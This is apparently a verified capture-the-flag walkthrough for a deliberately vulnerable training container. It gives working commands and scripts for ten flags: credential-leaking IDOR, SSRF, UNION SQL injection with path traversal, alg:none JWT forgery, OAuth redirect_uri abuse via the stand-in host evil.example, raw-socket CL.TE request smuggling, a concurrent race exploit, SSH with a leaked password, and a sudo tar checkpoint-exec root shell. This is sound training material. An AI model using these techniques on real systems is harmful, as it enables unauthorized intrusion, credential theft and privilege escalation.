# Build Seven: Identity Overhaul — live walkthrough

Verified for real on 2026-12-17: provisioned a real instance through
`ctf-orchestrator` (`docker` backend) with a throwaway `team_secret`,
walked every stage via genuine exploitation (including a real raw-socket
CL.TE HTTP request smuggling desync and a genuine concurrent-request
race condition, not simulated), and cross-checked all 10 flag values
against the platform's HMAC formula. **No bugs found; nothing
changed.**

This box has by far the most alternate routes of any Palimpsest box
(per its own `app.py` docstring: flags 1 and 2 each have 3-5
independent bug classes that land on the exact same flag value). The
commands below are the PRIMARY route for each flag, not every
alternate — see `docker/app/app.py`'s module docstring for the full
list of alternates (XXE, OS command injection, SSTI, a Python-native
prototype-pollution analogue, insecure deserialization, and a chained
business-logic+CSRF+clickjacking+XSS route, all independently
confirmed to exist in the source even though not separately re-run
here).

## Full verified chain (primary route per flag)

```
docker run -d -e CTF_SECRET=<team_secret> -p 5000:5000 -p 8080:8080 -p 22:22 ctf-boxes/palimpsest-veteran-identityoverhaul:latest
```

**Flag 1** — info disclosure -> IDOR -> reflected-Origin/credentials
CORS -> SSRF into a loopback-only internal control plane:
```
curl http://<host>:5000/api/account/2
# -> leaks admin_token, internal_platform_token, and sync_svc's SSH password
curl -X POST http://<host>:5000/webhooks/verify -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:8600/internal/platform-status?auth=platform-ctrl-plane-identity-bf04"}'
# -> Flag 1, fetched by the SERVER on our behalf (genuine SSRF, port 8600 is never published)
```

**Flag 2** — SQLi (UNION) leaks a stored path, chained into
unrestricted path traversal pointed at a disguised non-image upload:
```
curl -G http://<host>:5000/search-exports --data-urlencode \
  "q=%zzz' UNION SELECT 999,path,path FROM platform_exports-- "
curl "http://<host>:5000/download?file=/app/static/uploads/seller_1_legacy-catalog-icon.png.xml"   # Flag 2
```

**Flag 3** — hand-rolled JWT verifier honors `alg: none` outright:
```python
import base64, json
b64u = lambda d: base64.urlsafe_b64encode(d).rstrip(b'=').decode()
token = f"{b64u(json.dumps({'alg':'none','typ':'JWT'}).encode())}.{b64u(json.dumps({'role':'admin'}).encode())}."
```
```
curl http://<host>:5000/identity/admin/panel -b "identity_token=<token above>"   # Flag 3
```

**Flag 4** — OAuth `redirect_uri` "allowlist" is really just "does
its host match my own Host header", which is attacker-controlled; a
second bug lets anyone redeem any authorization code:
```
curl -D - -o /dev/null "http://<host>:5000/oauth/authorize?supplier_id=1&redirect_uri=http://evil.example/cb&state=x" \
  -H "Host: evil.example"
# -> 302 Location: http://evil.example/cb?code=<code>
curl -X POST http://<host>:5000/oauth/token -d "code=<code>"   # -> access_token for supplier_id=1
curl http://<host>:5000/oauth/supplier-portal -H "Authorization: Bearer <access_token>"   # Flag 4
```

**Flag 5** — genuine CL.TE request smuggling. nginx (port 8080) frames
by Content-Length because it doesn't recognize the deliberately
misspelled `Transfer_Encoding` header; the backend behind it folds
underscores to hyphens and DOES recognize it as chunked, so a single
request nginx sees as one opaque body is parsed by the backend as a
short chunked request plus a second, smuggled one. Raw socket, not a
library (no HTTP client will let you send a malformed/duplicate
framing on purpose):
```python
import socket
smuggled = b"GET /admin-internal/promote HTTP/1.1\r\nHost: x\r\n\r\n"
body = b"0\r\n\r\n" + smuggled
req = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1\r\n"
       b"Content-Length: " + str(len(body)).encode() + b"\r\n"
       b"Transfer_Encoding: chunked\r\nConnection: keep-alive\r\n\r\n") + body
s = socket.create_connection(("<host>", 8080)); s.sendall(req); s.recv(65536)
```
Then read the result back through an entirely ordinary, nginx-ALLOWED
request (no smuggling needed for this part — the side effect already
persisted server-side):
```
curl http://<host>:8080/status   # {"promoted": true, "flag": "HLC{...}"}  -- Flag 5
```

**Flag 6** — race condition: a loyalty-coupon redemption with a
classic TOCTOU gap (check, 150ms of simulated work, then write) and no
locking. Fire many concurrent redemptions — every one that lands
inside that window sees "not yet redeemed" and adds its own +100:
```python
import concurrent.futures, urllib.request, json
def fire(_):
    req = urllib.request.Request("http://<host>:5000/loyalty/redeem",
        data=json.dumps({"user_id":1,"coupon":"WELCOME100"}).encode(),
        headers={"Content-Type":"application/json"})
    return urllib.request.urlopen(req, timeout=5).read()
with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    list(ex.map(fire, range(20)))
```
20 concurrent requests reliably pushed the balance from 0 to 2000
(threshold is 1000) in testing:
```
curl "http://<host>:5000/loyalty/vip-flag?user_id=1"   # Flag 6
```

**Flags 7 & 8** — SSH in with the password leaked via Flag 1's IDOR:
```
ssh sync_svc@<host>   # password: Overhaul2026!
cat user.txt    # Flag 7
cat notes.txt   # Flag 8 + the sudo/tar hint
sudo -l         # (ALL) NOPASSWD: /usr/bin/tar
```

**Flags 9 & 10** — GTFOBins `tar`, checkpoint-exec to a full root
shell:
```
sudo tar -cf /dev/null /root/root.txt --checkpoint=1 --checkpoint-action=exec=/bin/sh
id                                # uid=0(root)
cat /var/log/palimpsest_ops.log   # Flag 9
cat /root/root.txt                # Flag 10
```

All 10 values matched the independently-computed HMAC formula exactly.
